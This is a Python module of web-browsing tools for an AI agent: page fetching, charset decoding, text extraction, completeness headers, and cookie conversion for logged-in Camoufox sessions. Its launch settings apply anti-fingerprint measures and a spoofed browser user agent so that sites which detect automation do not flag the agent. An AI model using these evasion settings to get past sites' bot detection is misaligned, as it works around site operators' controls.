"""
DPC Agent — Browser Tools.

Provides web browsing capabilities for the embedded agent:
- Web page fetching and parsing
- Text extraction from URLs
- Basic web search integration

Note: Full browser automation (Playwright/Selenium) is not included
to keep dependencies minimal. These tools use simple HTTP requests.
"""

from __future__ import annotations

import asyncio
import codecs
import itertools
import functools
import hashlib
import html as html_module
import json
import logging
import os
import platform
import re
import ssl
import time
import queue
import threading
import uuid
from concurrent.futures import Future
from dataclasses import dataclass
from datetime import datetime, timezone
from html.parser import HTMLParser
from io import StringIO
from pathlib import Path
from typing import Any, Callable, Dict, List, NamedTuple, Optional, Tuple
# Bound here rather than imported inside the callee: the route gate resolves
# a host per request, and that is the hot path.
from urllib.parse import unquote as _unquote, urlparse as _urlparse

from .registry import ToolEntry, ToolContext
from ...managers.llama_server_supervisor import (
    BackgroundCallSkipped,
    CardHeldError,
    CardQueueRefusal,
    TakenOutOfTheCardQueue,
    a_background_call,
    current_card_hold,
)
from dpc_client_core.camoufox_binary import CamoufoxBinaryMissing

log = logging.getLogger(__name__)

# Try to import requests, fall back to urllib
try:
    import requests
    HAS_REQUESTS = True
except ImportError:
    import urllib.request
    import urllib.error
    HAS_REQUESTS = False


_HEADER_CHARSET_RE = re.compile(r"charset\s*=\s*[\"']?\s*([^\s;\"',]+)", re.IGNORECASE)
# Matches <meta charset=..> and <meta http-equiv="Content-Type" content="..; charset=..">.
_META_CHARSET_RE = re.compile(
    rb"<meta\s[^>]*?charset\s*=\s*[\"']?\s*([A-Za-z0-9_.:\-]+)", re.IGNORECASE
)
_XML_ENCODING_RE = re.compile(
    rb"^\s*<\?xml[^>]*?encoding\s*=\s*[\"']([A-Za-z0-9_.:\-]+)[\"']", re.IGNORECASE
)
_CHARSET_SNIFF_BYTES = 2048
# Browsers (WHATWG) read a declared latin-1 / ascii as windows-1252.
_BROWSER_CHARSET_ALIASES = {"iso8859-1": "cp1252", "latin-1": "cp1252", "ascii": "cp1252"}


def _codec_name(label: Optional[str]) -> Optional[str]:
    """Canonical Python codec name for a charset label, or None if unknown."""
    if not label:
        return None
    try:
        name = codecs.lookup(label.strip()).name
    except (LookupError, ValueError):
        return None
    return _BROWSER_CHARSET_ALIASES.get(name, name)


def _decode_body(
    raw: bytes,
    content_type: str = "",
    guess: Optional[Any] = None,
) -> str:
    """Decode a fetched body the way a browser would; never by locale.

    ``requests`` reads a ``text/*`` response without ``charset=`` as ISO-8859-1
    and ignores ``<meta charset>``, so UTF-8 pages came back as mojibake.
    Order: BOM, Content-Type ``charset=``, ``<meta>`` in the first 2 KB, XML
    declaration, strict UTF-8, ``guess()`` (a callable returning a codec
    label), windows-1252. The final decode replaces what it cannot read.
    """
    if not raw:
        return ""
    # UTF-32 first: its LE mark begins with the UTF-16 LE one.
    if raw.startswith((codecs.BOM_UTF32_LE, codecs.BOM_UTF32_BE)):
        return raw.decode("utf-32", errors="replace")
    if raw.startswith(codecs.BOM_UTF8):
        return raw.decode("utf-8-sig", errors="replace")
    if raw.startswith((codecs.BOM_UTF16_LE, codecs.BOM_UTF16_BE)):
        return raw.decode("utf-16", errors="replace")

    head = raw[:_CHARSET_SNIFF_BYTES]
    declared: List[Optional[str]] = []
    header_match = _HEADER_CHARSET_RE.search(content_type or "")
    if header_match:
        declared.append(_codec_name(header_match.group(1)))
    if "json" not in (content_type or "").lower():
        for pattern in (_META_CHARSET_RE, _XML_ENCODING_RE):
            found = pattern.search(head)
            if found:
                name = _codec_name(found.group(1).decode("ascii", errors="ignore"))
                # Wide codec named inside ASCII-compatible bytes: browsers read UTF-8.
                if name and name.startswith(("utf-16", "utf-32")):
                    name = "utf-8"
                declared.append(name)
    for name in declared:
        if name:
            return raw.decode(name, errors="replace")

    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        pass
    fallback = None
    if guess is not None:
        try:
            fallback = _codec_name(guess())
        except Exception:
            fallback = None
    return raw.decode(fallback or "cp1252", errors="replace")


def _fetch_url(url: str, timeout: int = 30) -> Dict[str, Any]:
    """
    Fetch content from a URL.

    Args:
        url: URL to fetch
        timeout: Request timeout in seconds

    Returns:
        Dict with success, content, and error fields
    """
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        # Prefer markdown/plain text — servers that support content negotiation
        # (GitHub, Reddit, many CMS) return clean content, cutting token usage 77–86%.
        # Falls back to HTML for servers that ignore the header.
        "Accept": "text/markdown, text/plain, text/html;q=0.9, */*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    }

    try:
        if HAS_REQUESTS:
            response = requests.get(url, headers=headers, timeout=timeout)
            response.raise_for_status()
            content_type = response.headers.get("Content-Type", "")
            raw = response.content
            head_bytes = raw[:512]
            if _detect_non_html(content_type, head_bytes):
                content = ""
            else:
                # Not response.text: it assumes ISO-8859-1 when the header has no charset.
                content = _decode_body(
                    raw, content_type, lambda: response.apparent_encoding
                )
            return {
                "success": True,
                "content": content,
                "status_code": response.status_code,
                "content_type": content_type,
                "head_bytes": head_bytes,
            }
        else:
            req = urllib.request.Request(url, headers=headers)
            # Create SSL context with system certificates for proper TLS verification
            ssl_context = ssl.create_default_context()
            with urllib.request.urlopen(req, timeout=timeout, context=ssl_context) as response:
                content_type = response.headers.get("Content-Type", "")
                raw = response.read()
                head_bytes = raw[:512]
                if _detect_non_html(content_type, head_bytes):
                    content = ""
                else:
                    content = _decode_body(raw, content_type)
                return {
                    "success": True,
                    "content": content,
                    "status_code": 200,
                    "content_type": content_type,
                    "head_bytes": head_bytes,
                }

    except Exception as e:
        return {"success": False, "error": str(e)}


class _TextExtractor(HTMLParser):
    """HTML parser that extracts text content, skipping script/style tags.

    Uses HTMLParser instead of regexps for robustness against malformed HTML
    and edge cases that regexp-based filtering misses (e.g., spaces before
    closing tags, attributes containing '>', malformed HTML).
    """

    def __init__(self):
        super().__init__()
        self.text = StringIO()
        self.skip_tags = {'script', 'style'}
        self.skip_depth = 0

    def handle_starttag(self, tag, attrs):
        """Track when we enter a script or style tag."""
        if tag in self.skip_tags:
            self.skip_depth += 1

    def handle_endtag(self, tag):
        """Track when we exit a script or style tag."""
        if tag in self.skip_tags and self.skip_depth > 0:
            self.skip_depth -= 1

    def handle_data(self, data):
        """Collect text data, skipping script/style content."""
        if self.skip_depth == 0:
            self.text.write(data)

    def get_text(self) -> str:
        """Get the extracted and cleaned text."""
        text = self.text.getvalue()

        # Clean up whitespace
        text = re.sub(r"\s+", " ", text)
        text = re.sub(r"\n\s*\n", "\n\n", text)

        return text.strip()


def _extract_text(html: str) -> str:
    """
    Extract readable text from HTML.

    Uses HTMLParser instead of regexps for robustness against malformed HTML
    and edge cases that regexp-based filtering misses. This addresses CodeQL
    warning py/bad-tag-filter about regexp-based HTML tag filtering.

    Args:
        html: HTML content

    Returns:
        Extracted text with script/style content removed
    """
    import html as html_module

    # Use HTMLParser to extract text, skipping script/style tags
    parser = _TextExtractor()
    parser.feed(html)
    parser.close()

    text = parser.get_text()

    # Decode HTML entities
    text = html_module.unescape(text)

    return text


_SIZE_PRESETS = {
    "s": 5000,
    "m": 10000,
    "l": 25000,
    "f": None,
}


_APP_SHELL_MARKERS = (
    'id="root"', "id='root'", 'id="app"', "id='app'",
    "__NEXT_DATA__", "data-reactroot", "ng-app",
    "window.__NUXT__", "__remixContext", "data-svelte",
)


def _page_signals(html: str, text: str) -> Dict[str, Any]:
    """What the fetched bytes themselves say about their own completeness.

    Three questions the tool used to answer with silence, and what is
    actually available to answer them without a second request:

    * did the transport cut the document — a body that ends in `</html>`
      was not cut short mid-stream. It does NOT establish that this is the
      page that was asked for: a CDN error page and a login wall are also
      complete documents.
    * can content appear after the first frame — a page with no script tags
      and no app-shell marker cannot render anything else, whatever its
      length. One with them can, and then the absence of further content is
      simply not established by a static fetch.
    * how much of the fetched bytes became text.

    Measured 2026-08-23: example.com is 559 chars of HTML, 0 script tags, no
    marker — complete and inert. habr.com/ru/articles/1072656 is 240 140
    chars with 14 script tags and `id="app"` — its article text arrives
    server-rendered, but the page is a JS application, so "51 685 chars is
    all of it" was never something the tool could know.
    """
    stripped = html.rstrip()
    scripts = len(re.findall(r"<script\b", html, re.I)) if html else 0
    markers = [m for m in _APP_SHELL_MARKERS if m in html] if html else []
    return {
        "html_chars": len(html),
        "text_chars": len(text),
        # No HTML means the question was not asked, not that the answer is no.
        # Measured 2026-08-24 over the 41 audit rows the line had collected:
        # 8 carried document_closed=false and 4 of those 8 had html_chars=0 —
        # rows where the body was never read (a clean-text content type takes
        # that route), so the detector was reporting "cut" for a reason that
        # has nothing to do with truncation. Half of the only signal this
        # instrument produces was its own artefact.
        "document_closed": bool(stripped.endswith("</html>")) if html else None,
        "script_tags": scripts,
        "app_shell_markers": markers,
        "js_capable": bool(scripts or markers),
    }


def _completeness_header(
    url: str,
    sig: Dict[str, Any],
    renderer: str,
    rendered_chars: Optional[int],
    shown: int,
    total: int,
    preset: str,
    session: Optional[str] = None,
    saved_to: Optional[str] = None,
    save_warning: Optional[str] = None,
) -> str:
    """The line the entry was opened for: three separate statements about
    completeness, never collapsed into one "truncated" or one silence.

    (c) the preset cut what was fetched — always known.
    (a) the transport cut the document — knowable from the body's own end.
    (b) content can appear after the first frame — knowable as *possible*,
        never as absent; a static fetch cannot prove a page has no more.

    Deliberately not a percentage. A web page has no total length until it
    is fully fetched, so any figure of "how much of the page" would be the
    same invented number the agent guessed by hand before this existed.
    """
    parts = [f"[browse_page {url}"]
    if sig.get("html_chars"):
        parts.append(f"fetched {sig['html_chars']} chars of HTML → {total} chars of markdown")
    else:
        parts.append(f"{total} chars")

    # Which browser served this, in the arguments the caller actually passed.
    # Deliberately not a statement about cookies: the session may carry a login
    # this call did not ask for, and naming one would be a claim nobody checked.
    if session:
        parts.append(f"session: {session}")

    if renderer == "camoufox":
        parts.append(
            f"renderer: browser (JS executed, {rendered_chars} chars) — this is what was"
            " visible at the moment of the snapshot; a page can still load more on scroll"
        )
    else:
        if sig.get("js_capable"):
            why = f"{sig.get('script_tags', 0)} script tags"
            if sig.get("app_shell_markers"):
                why += f", app-shell marker {sig['app_shell_markers'][0]}"
            note = (
                f"renderer: static fetch, JS NOT executed — this page runs JS ({why}),"
                " so content rendered after the first frame is not included and its"
                " absence is NOT established; pass verify=true to render and compare"
            )
            if rendered_chars is not None:
                note += f" (verify ran: browser saw {rendered_chars} chars)"
            parts.append(note)
        else:
            parts.append(
                "renderer: static fetch — no script tags and no app-shell marker,"
                " so nothing further can render into this page"
            )

    if sig.get("html_chars"):
        if sig.get("document_closed"):
            parts.append(
                "transport: body ends with </html>, so the stream was not cut short"
                " — this does not establish that it is the page you asked for, a CDN"
                " error page or a login wall is also a complete document"
            )
        else:
            parts.append(
                "transport: body does NOT end with </html> — it may have been cut"
                " before the end of the document"
            )

    # What the reader can actually do next. The old sentence offered a bigger
    # preset and nothing else, which fails twice: it offers 'l' to a caller who
    # already passed 'l', and every preset is cut again downstream at
    # TOOL_RESULT_CHAR_CAP, so a bigger one can return a page the model still
    # never sees. save_to is the only continuation that survives that second cut.
    from ..loop import TOOL_RESULT_CHAR_CAP

    if save_warning:
        parts.append(save_warning)
    if saved_to:
        parts.append(
            f"saved: all {total} chars written to {saved_to} — read it with"
            f" read_file(path, offset=, limit=)"
        )
    elif shown < total:
        bigger = {"s": "'m', 'l' or 'f'", "m": "'l' or 'f'", "l": "'f'"}.get(preset)
        how = f"use size={bigger}, or " if bigger else "use "
        parts.append(
            f"preset {preset} kept {shown} of {total} chars — {how}"
            f"save_to='page.md' to write the whole text to a file"
        )
    elif total > TOOL_RESULT_CHAR_CAP:
        parts.append(
            f"preset {preset} did not cut this: all {total} chars are here, but a tool"
            f" result is cut again at {TOOL_RESULT_CHAR_CAP} chars before it reaches you"
            f" — pass save_to='page.md' to read the rest with read_file"
        )
    else:
        parts.append(f"preset {preset} did not cut this: all {total} chars are here")
    return " | ".join(parts) + "]"


def _page_answer(
    header: str, full_text: str, body: str, saved_to: Optional[str],
) -> str:
    """Header, then the map of the saved file, then the body.

    The table of contents rides only on a saved page: its offsets are into the
    file, and printing them beside a body that was cut would point a reader at
    positions the answer does not contain.
    """
    toc = _markdown_toc(full_text) if saved_to else ""
    return f"{header}\n\n{toc}\n\n{body}" if toc else f"{header}\n\n{body}"


_TOC_MAX_ENTRIES = 40


def _markdown_toc(text: str, limit: int = _TOC_MAX_ENTRIES) -> str:
    """Headings with the line each one starts on, counted as `read_file` counts.

    Lines, not characters: `read_file` paginates with `lines[offset:offset+limit]`
    (`core.py:_paginate_content`), so a character offset handed to it is read as
    a line number and lands past the end of any real page. An offset that points
    at nothing is the defect this whole entry is about, one level down.
    """
    # `splitlines`, not `split("\n")`, because that is what `read_file` counts
    # with (`_paginate_content` → `content.splitlines(keepends=True)`). They
    # differ on a lone CR and on the other separators `splitlines` knows: a page
    # carrying one shifts every offset below it, which is the same defect as
    # counting characters, one layer smaller.
    entries = []
    for offset, line in enumerate(text.splitlines()):
        stripped = line.lstrip()
        if stripped.startswith("#"):
            hashes = len(stripped) - len(stripped.lstrip("#"))
            rest = stripped[hashes:]
            # ATX headings need the space. Without this a line of prose
            # starting with a hashtag is filed as a section of the page.
            if rest[:1].isspace() and rest.strip() and hashes <= 3:
                entries.append((hashes, rest.strip(), offset))
    if not entries:
        return ""
    shown = entries[:limit]
    lines = [
        f"{'  ' * (level - 1)}{title} @{start}" for level, title, start in shown
    ]
    if len(entries) > limit:
        lines.append(f"... and {len(entries) - limit} more headings")
    return (
        "[toc — line offsets into the saved file, for read_file(offset=, limit=)]\n"
        + "\n".join(lines)
    )


def _save_page_markdown(
    ctx, save_to: Optional[str], text: str,
) -> Tuple[Optional[str], Optional[str]]:
    """Write the whole markdown where `read_file` can page through it.

    Returns (path, warning); a write that fails is reported in the header
    rather than raised, because the page itself was fetched successfully.
    """
    if not save_to:
        return None, None
    try:
        from .core import _resolve_file_path

        target = _resolve_file_path(ctx, save_to, require_write=True)
        target.parent.mkdir(parents=True, exist_ok=True)
        # newline="" so the page is stored as it arrived. The default translates
        # "\n" to the platform's ending, which on Windows turns a page that
        # already uses CRLF into "\r\r\n" — read back through universal newlines
        # that is one blank line per line, and every TOC offset below the first
        # one is wrong. The web decides this file's endings, not the host.
        target.write_text(text, encoding="utf-8", newline="")
        return str(target), None
    except (PermissionError, OSError, ValueError) as exc:
        return None, f"save_to '{save_to}' failed: {type(exc).__name__}: {exc}"


def _rendered_page_answer(
    url: str, html: str, text: str, size: str, session: str,
    saved_to: Optional[str] = None, save_warning: Optional[str] = None,
) -> str:
    """The same header for the two `browse_page` paths a real browser serves.

    Until 2026-08-24 `use_auth` and `keep_open` returned a one-line
    `Content from … (markdown, auth=…/headed, N chars)`: no transport
    statement, no renderer statement, no preset statement — and the cut notice
    in the TAIL, which is where `_truncate_tool_result` removes it. The
    anonymous path had carried all four since 2026-08-23, so the three
    detectors were absent from exactly the two paths that reach a logged-in
    site, where "is this the page or a login wall" is the whole question.
    Observed in agent_001's own tool calls the same day:
    `Content from https://tomsk.hh.ru/… (markdown, headed, 407 chars)` — 407
    characters of a wall, announced as a page.

    `renderer="camoufox"` is not a guess here: both callers get their HTML
    from a live browser, so the honest sentence is the snapshot caveat rather
    than the static fetch's "JS NOT executed".
    """
    sig = _page_signals(html, text)
    full_text = text
    max_chars = _SIZE_PRESETS.get(size, _SIZE_PRESETS["m"])
    total = len(text)
    shown = min(total, max_chars) if max_chars else total
    if max_chars and total > max_chars:
        text = text[:max_chars]
    header = _completeness_header(
        url, sig, "camoufox", total, shown, total, size, session=session,
        saved_to=saved_to, save_warning=save_warning,
    )
    return _page_answer(header, full_text, text, saved_to)


def _browse_sync(url: str) -> Dict[str, Any]:
    result = _fetch_url(url)
    if not result["success"]:
        return result

    content = result["content"]
    content_type = result.get("content_type", "")
    non_html = _detect_non_html(content_type, result.get("head_bytes") or b"", content)
    if non_html:
        result["non_html_type"] = non_html
        result["text"] = ""
        result["signals"] = {}
        result["needs_js"] = False
        return result

    is_clean_text = any(ct in content_type for ct in ("text/markdown", "text/plain"))

    if is_clean_text:
        text = content
    else:
        try:
            import trafilatura
            text = trafilatura.extract(
                content,
                output_format="markdown",
                include_formatting=True,
                include_links=True,
                include_tables=True,
                favor_recall=True,
            )
        except Exception:
            text = None

        if not text:
            try:
                from ddgs import DDGS
                with DDGS() as ddgs:
                    extracts = list(ddgs.extract([url]))
                    if extracts and extracts[0].get("content"):
                        text = extracts[0]["content"]
            except Exception:
                pass

        if not text:
            text = _extract_text(content)

    result["text"] = text
    result["signals"] = _page_signals(content if not is_clean_text else "", text or "")
    # Historically: `len(text) < 200` alone. Measured 2026-08-23 — that fires
    # on example.com (113 chars of text, a complete document with ZERO script
    # tags), buying a 7-10 s Camoufox launch for a page no browser could add
    # anything to. The length still gates it, but a page has to be able to
    # render for rendering to be worth trying.
    result["needs_js"] = (
        not is_clean_text
        and len(text or "") < 200
        and result["signals"]["js_capable"]
    )
    return result


_CAMOUFOX_OS_MAP = {"Windows": "windows", "Darwin": "macos", "Linux": "linux"}


def _camoufox_launch_kwargs() -> Dict[str, Any]:
    """Anti-fingerprint hardening shared by every Camoufox call site.

    Why: defaults pass only `headless`; sites that aggressively fingerprint
    Firefox-based automation (x.com class) flag the resulting inconsistencies.
    `humanize` adds human-like cursor latency, `os` declares the real host
    platform so the spoofed fingerprint matches the TLS / network stack.

    `firefox_user_prefs` disables Firefox 109+ bounce-tracker protection,
    which classifies sites like x.com as redirect trackers and auto-purges
    their state every 3600 s without user activation — that fights the
    site's own session/storage management and can leave the client-side
    router half-loaded. Orthogonal to Camoufox stealth (which targets
    fingerprinting), so safe to disable for the agent profile.

    `geoip=True` would also help (timezone/locale from IP) but requires the
    optional `camoufox[geoip]` extra (~50 MB GeoLite2 DB). Skipped here to
    keep the install lightweight; add the extra and re-enable if needed.
    """
    kwargs: Dict[str, Any] = {
        "humanize": True,
        "firefox_user_prefs": {
            "privacy.bounceTrackingProtection.mode": 0,
            "pdfjs.disabled": True,
        },
    }
    cam_os = _CAMOUFOX_OS_MAP.get(platform.system())
    if cam_os:
        kwargs["os"] = cam_os
    # Excludes uBlock Origin when it is not installed, so the package never
    # fetches it inside a tool call.
    from dpc_client_core import camoufox_binary
    kwargs.update(camoufox_binary.addon_launch_kwargs())
    return kwargs


def _new_context_kwargs(headed: bool) -> Dict[str, Any]:
    """What every browser context this module opens is made with.

    Without `accept_downloads` the browser cancels a download instead of
    producing a file. With it the bytes land in a temp directory the context
    deletes at close, so `browser_download` copies them into the sandbox
    before returning. No `downloads_path`: one path set for the whole context
    would land outside the sandbox, and the tool resolves a directory per
    call instead.

    `no_viewport` for a visible window only — see `_open`.
    """
    kwargs: Dict[str, Any] = {"accept_downloads": True}
    if headed:
        kwargs["no_viewport"] = True
    return kwargs


def _attach_page_diagnostics(page, agent_id: str = "<anonymous>") -> None:
    """Surface Camoufox-side runtime events into dpc-client.log so anti-bot
    stubs, stalled JS challenges, page-level exceptions, or failed network
    requests are visible from the log without rerunning the call. Pure
    side-channel observability — no impact on extraction or auth flow.
    """
    def _on_console(msg) -> None:
        try:
            log.info(
                "camoufox.console[agent=%s,type=%s] %s",
                agent_id, msg.type, msg.text,
            )
        except Exception:
            pass

    def _on_pageerror(err) -> None:
        try:
            log.warning("camoufox.pageerror[agent=%s] %s", agent_id, err)
        except Exception:
            pass

    def _on_requestfailed(request) -> None:
        try:
            failure = request.failure or "unknown"
            log.warning(
                "camoufox.requestfailed[agent=%s] %s %s — %s",
                agent_id, request.method, request.url, failure,
            )
        except Exception:
            pass

    try:
        page.on("console", _on_console)
        page.on("pageerror", _on_pageerror)
        page.on("requestfailed", _on_requestfailed)
    except Exception as e:
        log.debug("attach diagnostics failed: %s", e)


_SESSION_DEAD_MARKERS = (
    "target page, context or browser has been closed",
    "browser has been closed",
    "browser closed",
    "connection closed",
    "target closed",
    "page closed",
    "browser is not connected",
    "session is closed",
)


def _is_session_dead(exc: BaseException) -> bool:
    """True when the exception says the browser/page is gone, as opposed
    to the navigation itself having failed.

    Everything that is not on this list — a timeout, an aborted load, a
    navigation superseded by another navigation — leaves a perfectly
    usable browser behind, and answering it by tearing the browser down
    costs a relaunch, the page state, and (headed) a window that vanishes
    and reappears in front of the user.
    """
    text = f"{type(exc).__name__}: {exc}".lower()
    return any(marker in text for marker in _SESSION_DEAD_MARKERS)


_NAVIGATION_MARKERS = (
    "execution context was destroyed",
    "cannot find context with specified id",
)
_NAVIGATION_RETRIES = 2
_NAVIGATION_SETTLE_TIMEOUT_MS = 5000
_NAVIGATION_SETTLE_PAUSE_MS = 250
# After a click, fill, select, download or tab switch, before the page's address is re-read
# for the per-navigation mark (Zcode #191 P3): a click returns before the navigation it
# started commits, so the address is read after a short pause and a bounded wait for the
# document that is there then.
_ACTION_SETTLE_PAUSE_MS = 300
_ACTION_SETTLE_TIMEOUT_MS = 3000


class PageKeptNavigating(RuntimeError):
    """Every attempt at an evaluate lost the page to a navigation."""


def _is_navigation_during_evaluate(exc: BaseException) -> bool:
    """True when `exc` says the page navigated under an `evaluate`.
    A dead session is never one: it matches `_is_session_dead` first."""
    if _is_session_dead(exc):
        return False
    text = str(exc).lower()
    return any(marker in text for marker in _NAVIGATION_MARKERS)


def _require_camoufox_binary() -> None:
    """Raise `CamoufoxBinaryMissing` instead of letting `Camoufox(...)` start
    the package's own 1.3 GB download inside a tool call (2026-10-21, Linux
    node: the first browse_page hung for minutes behind a tqdm bar nobody
    saw). An absent *package* is left to the import that follows, which has
    its own message."""
    from dpc_client_core import camoufox_binary

    reason = camoufox_binary.missing_reason()
    if reason is None or reason == "package_missing":
        return
    log.info("Camoufox launch refused: browser binary %s", reason)
    raise camoufox_binary.CamoufoxBinaryMissing(
        camoufox_binary.refusal_text(reason, asked=False, declined=False)
    )


async def _camoufox_binary_refusal(ctx: Any, exc: Exception) -> str:
    """The answer a browser tool gives when the binary is missing: asks the
    owner through the model-download consent flow (once per session, as for
    Whisper) and words the refusal by what that flow now knows."""
    from dpc_client_core import camoufox_binary

    reason = camoufox_binary.missing_reason() or "missing"
    service = getattr(getattr(ctx, "dpc_service", None), "model_download_service", None)
    asked = declined = False
    # A pin outside the package's range would be refused on the staged copy:
    # offer nothing, the refusal text says DPC needs an update.
    if service is not None and reason != "downloading" and camoufox_binary.pin_supported():
        try:
            await service.maybe_emit_required(
                camoufox_binary.DOWNLOAD_NAME,
                purpose=camoufox_binary.PURPOSE,
                consequence_if_declined=camoufox_binary.CONSEQUENCE_IF_DECLINED,
            )
            declined = service.get_status(camoufox_binary.DOWNLOAD_NAME).get("state") == "declined"
            asked = not declined
        except Exception:
            log.warning("could not offer the Camoufox browser download", exc_info=True)
    if reason == "package_missing":
        return str(exc)
    return camoufox_binary.refusal_text(reason, asked=asked, declined=declined)


def _browse_with_camoufox(url: str, agent_id: str = "<anonymous>") -> Optional[str]:
    try:
        from camoufox.sync_api import Camoufox
    except ImportError:
        return None

    # Outside the try below on purpose: a missing binary is the caller's to
    # report, not a fallback that quietly answers None.
    _require_camoufox_binary()
    try:
        with Camoufox(headless=True, **_camoufox_launch_kwargs()) as browser:
            page = browser.new_page()
            _attach_page_diagnostics(page, agent_id=agent_id)
            try:
                response = page.goto(url, wait_until="domcontentloaded", timeout=60000)
            except Exception as exc:
                if _is_download_starting_error(exc):
                    raise NonHtmlContentError(url, _guess_file_type_from_url(url) or "binary", "") from exc
                raise
            ct = _response_content_type(response)
            non_html = _detect_non_html(ct)
            if non_html:
                raise NonHtmlContentError(url, non_html, ct)
            html = page.content()
            non_html = _detect_non_html(ct, b"", html)
            if non_html:
                raise NonHtmlContentError(url, non_html, ct)

        return _html_to_markdown(html) or None
    except NonHtmlContentError:
        raise
    except Exception as e:
        log.warning(f"Camoufox fallback failed for {url}: {e}")
        return None


# ─────────────────────────────────────────────────────────────
# ADR-028 T4 — AuthBrowser (authenticated read-only Camoufox)
# ─────────────────────────────────────────────────────────────


class AuthRequiredError(Exception):
    """Raised when no cookies exist for the requested domain in the
    agent's vault. Surfaced to the agent as a re-login prompt."""


class AuthExpiredError(Exception):
    """Raised when cookies exist but have expired. Surfaced to the agent
    as a re-login prompt."""


def _to_playwright_cookies(cookies: list[dict]) -> list[dict]:
    """Convert DPC snake_case Cookie dicts → Playwright camelCase format.

    Mirrors the T1 spike `normalize_cookie()` output:
      httponly → httpOnly, samesite → sameSite. expires stays as Unix
      epoch seconds (Playwright accepts numeric). Empty samesite is
      omitted rather than passed as None (Playwright rejects None)."""
    out = []
    for c in cookies:
        pc = {
            "name": c["name"],
            "value": c["value"],
            "domain": c.get("domain") or "",
            "path": c.get("path") or "/",
            "secure": bool(c.get("secure", False)),
            "httpOnly": bool(c.get("httponly", False)),
        }
        if c.get("expires") is not None:
            pc["expires"] = c["expires"]
        if c.get("samesite"):
            pc["sameSite"] = c["samesite"]
        out.append(pc)
    return out


def _from_playwright_cookies(cookies: list[dict]) -> list[dict]:
    """Reverse of `_to_playwright_cookies`: Playwright camelCase →
    DPC snake_case format the vault writes. Used by ADR-029 Task 004
    by the cookie writeback that copies a session's jar to the vault."""
    out = []
    for c in cookies:
        sc = {
            "name": c["name"],
            "value": c["value"],
            "domain": c.get("domain") or "",
            "path": c.get("path") or "/",
            "secure": bool(c.get("secure", False)),
            "httponly": bool(c.get("httpOnly", False)),
        }
        expires = c.get("expires")
        if expires is not None and expires > 0:
            sc["expires"] = expires
        if c.get("sameSite"):
            sc["samesite"] = c["sameSite"]
        out.append(sc)
    return out


def _jar_fingerprint(items: list[dict]) -> str:
    """A stable identity for one jar-shaped snapshot, for the skip in
    `_sync_cookies_to_vault`.

    Order is not part of a jar's meaning — the same cookies arrived in a
    different order are the same jar — so it is sorted away, and every
    field the vault writes is in the print, so a change in any of them is
    a change worth writing. A digest rather than the bytes only because
    the print is kept for the session's life, one per jar."""
    return hashlib.sha1(json.dumps(
        sorted(items, key=lambda c: (
            c.get("domain") or "", c.get("path") or "", c.get("name") or "",
        )),
        sort_keys=True,
    ).encode("utf-8")).hexdigest()


class _WritebackTally(NamedTuple):
    """What one cookie writeback did, in the terms its audit row carries.

    Counts and one flag, never a cookie: enough to answer whether a
    sign-in reached the vault without opening the jar, which is the thing
    the audit exists to replace. `jars` is here because a scope of two
    domains writes two of them and a cookie count alone cannot say both
    were reached. `session_cookie` takes the vault's own word — a cookie
    with no live `expires`, which `web_auth.filter_expired` keeps for that
    reason — and stays a flag, since a count of them reads as a number of
    logins, which no jar can say.

    `unchanged` counts jars left as this session last wrote them — a
    writeback that wrote nothing because nothing changed, which is the
    answer the window probe needs to keep a half-minute cadence from
    stamping `authenticated_at` on every tick. `protected` names the jars
    the periodic path declined to displace (see
    `web_auth.save_cookies`), which is a refusal of a different kind than
    `refused`: nothing was lost, and the stored jar is the one that
    stayed."""

    cookies: int
    refused: list[str]
    jars: int
    session_cookie: bool
    unchanged: int
    protected: list[str]


# Hostname per origin, for the route gate: one page load asks for the same
# few origins hundreds of times and the parse is the bulk of what a repeated
# request costs. Bounded because the asking is driven by the page.
_HOST_CACHE: dict[str, str] = {}
_HOST_CACHE_MAX = 512


def _url_host(url: str) -> str:
    """Lowercased hostname, or "" for anything that has none."""
    try:
        # Everything up to the path; the authority alone decides the host, so
        # every URL sharing this prefix shares the answer `urlparse` gives.
        end = url.find("/", 8)
        origin = url if end == -1 else url[:end]
        host = _HOST_CACHE.get(origin)
        if host is None:
            host = (_urlparse(url).hostname or "").lower()
            if len(_HOST_CACHE) >= _HOST_CACHE_MAX:
                _HOST_CACHE.clear()
            _HOST_CACHE[origin] = host
        return host
    except Exception:
        return ""


# These take the request, not the route: the gate runs per request and
# resolving `route.request` again for each field is work the repeat case
# does not need.
def _request_method(request) -> str:
    try:
        return request.method or ""
    except Exception:
        return ""


def _request_resource_type(request) -> str:
    try:
        return request.resource_type or ""
    except Exception:
        return ""


def _request_initiator(request) -> str:
    """URL of the frame that made this request, or "" when none is readable.

    In an ungated window this is the only field separating "the site called
    its identity provider" from "something went out on its own"."""
    try:
        frame = request.frame
        return (frame.url if frame is not None else "") or ""
    except Exception:
        return ""


def _domain_matches(url: str, etld1: str) -> bool:
    """Check whether URL host is the same eTLD+1 as `etld1` (or a
    subdomain of it). Prevents leaking cookies to unrelated hosts that
    happen to embed the auth-domain string in their URL (path / query
    params / fragments)."""
    host = _urlparse(url).hostname
    if not host:
        return False
    host = host.lower()
    etld1 = etld1.lower()
    return host == etld1 or host.endswith("." + etld1)


# S144 SHUTDOWN-PIPE-DRAIN: process-wide registry of live AuthBrowser
# (Camoufox) instances. Populated by `__enter__` / `_open`, drained by
# `close()` / `__exit__`. CoreService.shutdown() iterates and closes
# remaining entries so Camoufox subprocesses are not left holding IOCP
# overlapped reads when the asyncio loop tears down (the symptom was
# Mike's "IocpProactor overlapped#=1 ... running for 159s" log after
# every clean shutdown that followed a popup-fallback session).
#
# Set semantics (not list): tools that legitimately spawn nested
# AuthBrowser contexts will register both, and removing the inner one
# via `discard` is a no-op for the outer. Mutated from worker threads
# via _auth_browse_html / _auth_browse — Python's `set` is thread-safe
# for add/discard against single elements per the GIL contract; no
# Lock needed.
_active_camoufox_browsers: set["AuthBrowser"] = set()


def get_active_camoufox_browsers() -> set["AuthBrowser"]:
    """Accessor for CoreService.shutdown() — returns the live set
    (mutation is intentional). Defensive copy is the caller's job."""
    return _active_camoufox_browsers


# ADR-029 Task 002: dict registry for stateful per-agent sessions.
# Parallel to _active_camoufox_browsers (set), which keeps the S144
# shutdown defense — set tracks ALL live AuthBrowser instances
# regardless of mode; dict is the lookup path for the keep_open=True
# stateful flow.
